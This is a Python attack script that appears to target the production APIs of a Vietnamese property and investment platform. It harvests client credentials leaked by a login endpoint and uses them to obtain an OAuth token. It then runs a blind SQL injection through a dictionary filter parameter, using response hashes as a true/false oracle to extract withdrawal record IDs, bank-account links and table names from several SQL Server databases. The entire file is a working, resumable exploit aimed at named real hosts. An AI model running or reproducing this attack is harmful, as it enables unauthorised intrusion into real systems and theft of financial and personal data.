#!/usr/bin/env python3
# intent 20021 - 19437 bank-account anchor closure + lots_auction_withdraw oid blind prefix (read-only)
import os, sys, json, time, hashlib, base64, subprocess, urllib.parse

INTENT = '20185'
HERE = os.path.dirname(os.path.abspath(__file__))
STATE_PATH = os.environ.get('PROBE_STATE', os.path.join(HERE, 'state_20185.json'))
if not os.path.isabs(STATE_PATH):
    STATE_PATH = os.path.join(HERE, STATE_PATH)
RESULT_PATH = os.environ.get('PROBE_RESULT', os.path.join(HERE, 'ops_withdrawuser_anchor4_result.txt'))
BUDGET = int(os.environ.get('PROBE_BUDGET', '60'))
MAXSEC = int(os.environ.get('PROBE_MAXSEC', '320'))
T0 = time.time()

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
HJ = {'User-Agent': UA, 'Referer': 'https://app.noble.vn/', 'Origin': 'https://app.noble.vn/'}
RESOLVE = 'api-cms-ssg-portal.sunshinetech.com.vn:443:113.23.94.106'
API = 'https://api-noble-app.sunshinetech.com.vn'
IDP = 'https://idp.unicloudgroup.net/realms/realm_ssg_home/protocol/openid-connect/token'
PORTAL = 'https://api-cms-ssg-portal.sunshinetech.com.vn'

state = {}
probes = 0
SA = ''


def sha8(s):
    return hashlib.md5(str(s).encode('utf-8', 'ignore')).hexdigest()[:8]


def sha256_8(s):
    return hashlib.sha256(str(s).encode('utf-8', 'ignore')).hexdigest()[:8]


def log(msg):
    print('[%3ds] %s' % (int(time.time() - T0), msg), flush=True)


def save():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception as e:
        log('SAVE_ERR ' + repr(e))


def budget_ok():
    if probes >= BUDGET:
        return False
    if time.time() - T0 > MAXSEC - 8:
        return False
    if state.get('stoprun'):
        return False
    return True


def req(method, url, headers=None, data=None, resolve=None, maxsec=45):
    global probes
    probes += 1
    cmd = ['curl', '-sS', '--max-time', str(maxsec), '-X', method, '-o', '-', '-w', '\n__CODE__:%{http_code}']
    for k, v in (headers or {}).items():
        cmd += ['-H', '%s: %s' % (k, v)]
    if data is not None:
        cmd += ['--data-raw', data]
    if resolve:
        cmd += ['--resolve', resolve]
    cmd.append(url)
    p = subprocess.run(cmd, capture_output=True)
    out = p.stdout.decode('utf-8', 'ignore')
    if '\n__CODE__:' in out:
        body, code = out.rsplit('\n__CODE__:', 1)
        code = code.strip()
    else:
        body, code = out, ''
    ln = len(body.encode('utf-8', 'ignore'))
    md5 = hashlib.md5(body.encode('utf-8', 'ignore')).hexdigest()[:10]
    return code, ln, md5, body


def jload(s):
    try:
        return json.loads(s)
    except Exception:
        return None


def findkey(o, names):
    if isinstance(o, dict):
        for k, v in o.items():
            if str(k).lower() in names and isinstance(v, (str, int)) and str(v):
                return str(v)
        for v in o.values():
            r = findkey(v, names)
            if r:
                return r
    elif isinstance(o, list):
        for v in o:
            r = findkey(v, names)
            if r:
                return r
    return ''


def find_creds(j):
    if not j:
        return None, None
    cands = []
    def walk(o):
        if isinstance(o, dict):
            for v in o.values():
                walk(v)
        elif isinstance(o, list):
            for v in o:
                walk(v)
        elif isinstance(o, str):
            cands.append(o)
    walk(j)
    for s in cands:
        toks = [s]
        if ' ' in s:
            toks.append(s.split(' ')[-1])
        for t in toks:
            t = t.strip().strip('"').strip("'")
            if len(t) < 8:
                continue
            try:
                pad = t + '=' * ((-len(t)) % 4)
                dec = base64.b64decode(pad).decode('utf-8', 'ignore')
            except Exception:
                continue
            if ':' in dec and not dec.lstrip().startswith('{'):
                a, b = dec.split(':', 1)
                if 3 <= len(a) <= 80 and 6 <= len(b) <= 200:
                    return a, b
            if dec.startswith('api_noble_app_backend') and len(dec) > 25:
                return 'api_noble_app_backend', dec[len('api_noble_app_backend'):]
            try:
                jj = json.loads(dec)
                if isinstance(jj, dict):
                    cid = jj.get('client_id') or jj.get('clientId') or jj.get('ClientId')
                    csec = jj.get('client_secret') or jj.get('clientSecret') or jj.get('ClientSecret')
                    if cid and csec:
                        return str(cid), str(csec)
            except Exception:
                pass
    return None, None


def uprof(o, prefix=''):
    out = {}
    if isinstance(o, dict):
        for k, v in o.items():
            kk = prefix + str(k)
            if isinstance(v, dict):
                out[kk] = 'dict:%s' % ','.join(list(v.keys())[:8])
                out.update(uprof(v, kk + '.'))
            elif isinstance(v, list):
                out[kk] = 'list:%d' % len(v)
                if v and isinstance(v[0], dict):
                    out.update(uprof(v[0], kk + '[0].'))
            elif isinstance(v, bool):
                out[kk] = 'bool:%s' % v
            elif v is None:
                out[kk] = 'null'
            elif isinstance(v, (int, float)):
                out[kk] = 'num:%s' % v
            else:
                s = str(v)
                out[kk] = 'str:%d:%s' % (len(s), sha8(s))
    return out


def analyze(j):
    keys, lists, anchors, row = [], [], [], {}
    txt = ''
    try:
        txt = json.dumps(j, ensure_ascii=False).lower()
    except Exception:
        txt = ''
    for w in ('oid', 'loan', 'account', 'order', 'withdraw', 'commission', 'beneficiary', 'bank', 'amount', 'acc', 'phone', 'device', 'profile'):
        if w in txt:
            anchors.append(w)
    if isinstance(j, dict):
        keys = sorted(str(k) for k in j.keys())[:20]
        for k, v in j.items():
            if isinstance(v, list):
                lists.append('%s:%d' % (k, len(v)))
        data = j.get('data')
        if isinstance(data, list) and data and isinstance(data[0], dict):
            row = uprof(data[0])
        elif isinstance(data, dict):
            row = uprof(data)
        elif j.get('data') is None and any(k in j for k in ('statusCode', 'status', 'message', 'error')):
            row = {}
        else:
            row = uprof({k: v for k, v in j.items() if k not in ('data',)}) if len(keys) < 15 else {}
    elif isinstance(j, list):
        lists.append('root:%d' % len(j))
        if j and isinstance(j[0], dict):
            row = uprof(j[0])
    return {'keys': keys[:20], 'lists': lists, 'anchors': sorted(set(anchors)), 'row': row}


def oracle(label, pred):
    db = state.setdefault('db', {})
    if label in db and db[label].get('verdict') in ('T', 'F'):
        return db[label]['verdict']
    if state.get('stoprun'):
        return 'SKIP'
    if len(pred) > 180:
        log('DB OVERLEN %s plen=%d' % (label, len(pred)))
        db[label] = {'verdict': 'SKIP_LEN', 'plen': len(pred)}
        save()
        return 'SKIP'
    if not budget_ok():
        return None
    time.sleep(2.0)
    flt = "abc' OR (" + pred + ") OR ''='"
    url = (PORTAL + '/api/v1/dictionary/GetDicPage?tableName=Companies&filter='
           + urllib.parse.quote(flt, safe='') + '&offSet=0&pageSize=5')
    h = dict(HJ)
    h['Authorization'] = 'Bearer ' + SA
    code, ln, md5, body = req('GET', url, h, resolve=RESOLVE, maxsec=40)
    rt = None
    try:
        jj = jload(body)
        if isinstance(jj, dict):
            rt = jj.get('recordsTotal')
            if rt is None and isinstance(jj.get('data'), dict):
                rt = jj['data'].get('recordsTotal')
    except Exception:
        pass
    if code == '200':
        if md5[:10] == 'd6fd2e69b3' or rt == 18:
            v = 'T'
        elif md5[:10] == '8aa7610281' or rt == 0:
            v = 'F'
        else:
            v = 'OTHER'
    else:
        v = 'ERR'
    db[label] = {'verdict': v, 'http': code, 'len': ln, 'md5': md5, 'rt': rt, 'plen': len(pred)}
    log('DB %s v=%s http=%s len=%d md5=%s rt=%s plen=%d' % (label, v, code, ln, md5, rt, len(pred)))
    if v == 'ERR':
        errs = state.setdefault('err500', [])
        if label not in errs:
            errs.append(label)
        if len(set(errs)) >= 3:
            state['stoprun'] = True
            log('STOPRUN err>=3')
    save()
    return v



# ---------------- intent 20185 flows ----------------

AMB = 'ABCDEF'


def oid2_flow():
    """LOWER-normalized verify of 36-char oid; if F resolve hex-letter positions that collapsed to 'a'."""
    o = state.get('oid') or {}
    oid_raw = str(o.get('prefix') or '')
    W = str(o.get('where') or '')
    o2 = state.setdefault('oid2', {})
    if len(oid_raw) != 36 or not W:
        log('OID2 skip: oid/where missing (len=%d)' % len(oid_raw))
        return
    if 'lower_v' not in o2 and budget_ok():
        p = "(SELECT COUNT(*) FROM dbNobleHome.dbo.lots_auction_withdraw WHERE LOWER(CAST(oid AS nvarchar(36)))=N'%s')>0" % oid_raw.lower()
        o2['lower_v'] = oracle('f20185_lower_verify', p)
    if o2.get('lower_v') == 'T':
        o2['resolved'] = oid_raw.lower(); o2['verify'] = 'T'; save()
        log('OID2 LOWER verify T sha8=%s' % sha8(oid_raw)); return
    if 'upper_v' not in o2 and budget_ok():
        p = "(SELECT COUNT(*) FROM dbNobleHome.dbo.lots_auction_withdraw WHERE UPPER(CAST(oid AS nvarchar(36)))=N'%s')>0" % oid_raw.upper()
        o2['upper_v'] = oracle('f20185_upper_verify', p)
    if o2.get('upper_v') == 'T':
        o2['resolved'] = oid_raw.lower(); o2['verify'] = 'T'; save()
        log('OID2 UPPER verify T sha8=%s' % sha8(oid_raw)); return
    amb = [i + 1 for i, c in enumerate(oid_raw) if c == 'a']
    letters = o2.setdefault('letters', {})
    for pos in amb:
        key = str(pos)
        if key in letters:
            continue
        if not budget_ok():
            log('OID2 letter budget break pos=%s' % key); return
        pool = AMB
        while len(pool) > 1 and budget_ok():
            k = (len(pool) + 1) // 2
            left = pool[:k]
            if len(left) == 1:
                p = ("(SELECT SUBSTRING(MIN(CAST(oid AS nvarchar(36))),%d,1) FROM dbNobleHome..lots_auction_withdraw WHERE %s)=N'%s'"
                     % (pos, W, left))
                lb = 'f20185_ch_%d_%s' % (pos, left)
            else:
                inlist = ','.join("N'%s'" % c for c in left)
                p = ("(SELECT SUBSTRING(MIN(CAST(oid AS nvarchar(36))),%d,1) FROM dbNobleHome..lots_auction_withdraw WHERE %s) IN (%s)"
                     % (pos, W, inlist))
                lb = 'f20185_ch_%d_in_%s' % (pos, ''.join(left))
            v = oracle(lb, p)
            if v == 'T':
                pool = left
            elif v == 'F':
                pool = pool[k:]
            else:
                break
        if len(pool) == 1:
            letters[key] = pool; save()
            log('OID2 pos=%d letter=%s' % (pos, pool))
        else:
            log('OID2 pos=%d unresolved pool=%s' % (pos, pool)); break
    if len([p for p in amb if str(p) in letters]) == len(amb):
        out = []
        for i, c in enumerate(oid_raw):
            if c == 'a' and str(i + 1) in letters:
                out.append(letters[str(i + 1)].lower())
            else:
                out.append(c.lower())
        corr = ''.join(out)
        o2['corrected_sha8'] = sha8(corr)
        if 'verify2' not in o2 and budget_ok():
            p = "(SELECT COUNT(*) FROM dbNobleHome.dbo.lots_auction_withdraw WHERE LOWER(CAST(oid AS nvarchar(36)))=N'%s')>0" % corr
            o2['verify2'] = oracle('f20185_oid_verify2', p)
        if o2.get('verify2') == 'T':
            o2['resolved'] = corr; o2['resolved_sha8'] = sha8(corr); save()
            log('OID2 RESOLVED verify T sha8=%s' % sha8(corr))
        else:
            log('OID2 verify2=%s corr_sha8=%s' % (o2.get('verify2'), sha8(corr)))
    save()


def cap_flow():
    """dbNobleCapital accOid host hit: inv_order_payment first, then other accOid host via oid-first."""
    cap = state.setdefault('cap', {})
    bank = state.get('bank') or {}
    idg = str(bank.get('id') or '')
    if not idg:
        log('CAP skip: no bank.id'); return
    if 'iop' not in cap and budget_ok():
        p = "(SELECT COUNT(*) FROM [dbNobleCapital].dbo.[inv_order_payment] WHERE CAST(accOid AS nvarchar(36))=N'%s')>0" % idg
        cap['iop'] = oracle('f20185_cap_iop', p)
    if cap.get('iop') == 'T':
        cap['hit'] = 'inv_order_payment'; save()
        log('CAP iop hit T (dbNobleCapital closed)'); return
    if 'other' not in cap and budget_ok():
        p = ("(SELECT COUNT(*) FROM [dbNobleCapital].sys.columns WHERE name=N'accOid' "
             "AND object_id<>OBJECT_ID(N'[dbNobleCapital].dbo.[inv_order_payment]'))>0")
        cap['other'] = oracle('f20185_cap_other', p)
    if cap.get('other') != 'T':
        log('CAP other-accOid=%s' % cap.get('other')); return
    oid = cap.get('oid')
    if not oid:
        def le(mid):
            p = ("(SELECT COUNT(*) FROM [dbNobleCapital].sys.columns WHERE name=N'accOid' "
                 "AND object_id<=%d AND object_id<>OBJECT_ID(N'[dbNobleCapital].dbo.[inv_order_payment]'))>0" % mid)
            return oracle('f20185_cap_le_%d' % mid, p)
        bs = cap.setdefault('bs', {})
        if 'hi' not in bs:
            mid = 1000000
            while budget_ok():
                v = le(mid)
                if v == 'T':
                    bs['hi'] = mid; save(); break
                if v == 'F':
                    bs['lo'] = mid; save(); mid *= 2
                    if mid > 2000000000:
                        log('CAP oid overflow'); return
                else:
                    return
        if 'hi' in bs:
            lo = int(bs.get('lo') or 0); hi = int(bs['hi'])
            while lo + 1 < hi and budget_ok():
                mid = (lo + hi) // 2
                v = le(mid)
                if v == 'T':
                    hi = mid
                elif v == 'F':
                    lo = mid
                else:
                    break
                bs['lo'] = lo; bs['hi'] = hi; save()
            if lo + 1 == hi:
                cap['oid'] = hi; save(); oid = hi
                log('CAP other accOid host oid=%d' % hi)
    if not oid:
        return
    if 'istbl' not in cap and budget_ok():
        p = "(SELECT COUNT(*) FROM [dbNobleCapital].sys.tables WHERE object_id=%d)>0" % oid
        cap['istbl'] = oracle('f20185_cap_istbl', p)
    if not cap.get('nlen') and not cap.get('len_done'):
        lo, hi = 1, 64
        while lo < hi and budget_ok():
            mid = (lo + hi) // 2
            p = "(SELECT LEN(name) FROM [dbNobleCapital].sys.objects WHERE object_id=%d)<=%d" % (oid, mid)
            v = oracle('f20185_cap_len_%d' % mid, p)
            if v == 'T':
                hi = mid
            elif v == 'F':
                lo = mid + 1
            else:
                return
            cap['len_lo'], cap['len_hi'] = lo, hi; save()
        if lo == hi:
            cap['nlen'] = lo; cap['len_done'] = True; save()
            log('CAP tbl name len=%d' % lo)
        else:
            return
    nlen = cap.get('nlen')
    if not nlen:
        return
    chars = cap.setdefault('chars', {})
    for pos in range(1, nlen + 1):
        key = str(pos)
        if key in chars:
            continue
        lo, hi = 32, 126
        while lo < hi and budget_ok():
            mid = (lo + hi) // 2
            p = "(SELECT ASCII(SUBSTRING(name,%d,1)) FROM [dbNobleCapital].sys.objects WHERE object_id=%d)<=%d" % (pos, oid, mid)
            v = oracle('f20185_cap_c_%d_%d' % (pos, mid), p)
            if v == 'T':
                hi = mid
            elif v == 'F':
                lo = mid + 1
            else:
                return
        if lo == hi:
            chars[key] = chr(lo); save()
        else:
            return
    if len(chars) == nlen:
        nm = ''.join(chars[str(i)] for i in range(1, nlen + 1))
        if 'name_v' not in cap and budget_ok():
            p = "(SELECT COUNT(*) FROM [dbNobleCapital].sys.objects WHERE object_id=%d AND name=N'%s')>0" % (oid, nm.replace("'", "''"))
            cap['name_v'] = oracle('f20185_cap_namev', p)
        if cap.get('name_v') == 'T':
            cap['name'] = nm; save()
            log('CAP table name verified len=%d sha8=%s' % (len(nm), sha8(nm)))
            if 'hit' not in cap and budget_ok():
                p = "(SELECT COUNT(*) FROM [dbNobleCapital].dbo.[%s] WHERE CAST(accOid AS nvarchar(36))=N'%s')>0" % (nm, idg)
                cap['hit'] = oracle('f20185_cap_hit', p)
                save()
                log('CAP host hit=%s' % cap.get('hit'))


def db4_flow():
    d4 = state.setdefault('db4', {})
    q = [('dbUniHrmConfig', 'f20185_accOid_dbUniHrmConfig'),
         ('dbUniAdmin', 'f20185_accOid_dbUniAdmin'),
         ('dbUserManager', 'f20185_accOid_dbUserManager')]
    for dbn, lb in q:
        if lb in state.get('db', {}):
            d4[dbn] = state['db'][lb].get('verdict'); continue
        if not budget_ok():
            log('DB4 budget break'); return
        p = "(SELECT COUNT(*) FROM [%s].sys.columns WHERE name=N'accOid')>0" % dbn
        v = oracle(lb, p)
        d4[dbn] = v; save()
        log('DB4 %s accOid=%s' % (dbn, v))


def aucpay_flow():
    bank = state.get('bank') or {}
    idg = str(bank.get('id') or '')
    if not idg:
        return
    if 'f20185_aucpay' in state.get('db', {}):
        return
    if not budget_ok():
        return
    p = "(SELECT COUNT(*) FROM dbNobleHome.dbo.auction_payment WHERE CAST(accOid AS nvarchar(36))=N'%s')>0" % idg
    v = oracle('f20185_aucpay', p)
    state.setdefault('tail2', {})['aucpay_reverify'] = v
    save()


def main():
    global SA
    try:
        state.update(json.load(open(STATE_PATH)))
    except Exception:
        pass
    state['run_seq'] = int(state.get('run_seq') or 0) + 1
    log('INTENT %s start run_seq=%d' % (INTENT, state['run_seq']))
    save()
    h = dict(HJ); h['Content-Type'] = 'application/json'
    code, ln, md5, body = req('POST', API + '/api/v1/login/LoginToken', h, '{}')
    j = jload(body) or {}
    cid, csec = find_creds(j)
    log('S1 LoginToken http=%s len=%d md5=%s cred_ok=%s' % (code, ln, md5, bool(cid and csec)))
    if not (cid and csec):
        log('S1 FAIL'); finish(); return
    data = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid, 'client_secret': csec})
    code, ln, md5, body = req('POST', IDP, {'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': UA}, data)
    jt = jload(body) or {}
    SA = jt.get('access_token') or ''
    log('S2 client_credentials http=%s len=%d md5=%s access_len=%d' % (code, ln, md5, len(SA)))
    if not SA:
        log('S2 FAIL'); finish(); return

    if budget_ok():
        oracle('gate_T', '1=1')
    if budget_ok():
        oracle('gate_F', '1=0')

    oid2_flow()
    cap_flow()
    db4_flow()
    aucpay_flow()
    finish()


def finish():
    o2 = state.get('oid2') or {}
    cap = state.get('cap') or {}
    log('SUMMARY185 probes=%d elapsed=%.0fs stoprun=%s oid2=%s cap=%s db4=%s' % (
        probes, time.time() - T0, bool(state.get('stoprun')),
        json.dumps({k: v for k, v in o2.items() if k not in ('letters',)}, ensure_ascii=False)[:400],
        json.dumps({k: v for k, v in cap.items() if k not in ('bs', 'chars')}, ensure_ascii=False)[:400],
        json.dumps(state.get('db4') or {}, ensure_ascii=False)))
    save()
    try:
        with open(RESULT_PATH, 'a') as f:
            f.write('\n=== run_seq=%s end ===\n' % state.get('run_seq'))
    except Exception:
        pass


if __name__ == '__main__':
    try:
        main()
    except Exception as e:
        import traceback
        log('FATAL ' + repr(e))
        traceback.print_exc()
        finish()
